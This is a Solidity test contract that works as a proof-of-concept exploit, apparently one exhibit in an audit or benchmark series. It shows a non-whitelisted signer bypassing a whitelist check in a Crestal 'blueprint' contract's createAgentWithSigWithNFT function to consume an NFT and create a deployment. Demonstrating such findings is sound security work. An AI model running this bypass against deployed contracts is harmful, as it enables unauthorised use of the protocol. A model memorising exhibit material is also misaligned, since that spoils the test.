// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        MockERC721 nft = new MockERC721();
        uint256 tokenId = 424242;
        nft.mint(attacker, tokenId);

        // Normal admin setup: point the protocol at the NFT contract.
        blueprint.setNFTContractAddress(address(nft));

        bytes32 pid = keccak256(abi.encodePacked("attacker-project", block.timestamp, attacker));
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid,
            proposal,
            address(0),
            url,
            sig,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentWithSigWithNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: non-whitelisted signer consumed the NFT and created a deployment.
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "NFT token not marked Pickup");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "deployment request not created"
        );
    }
}
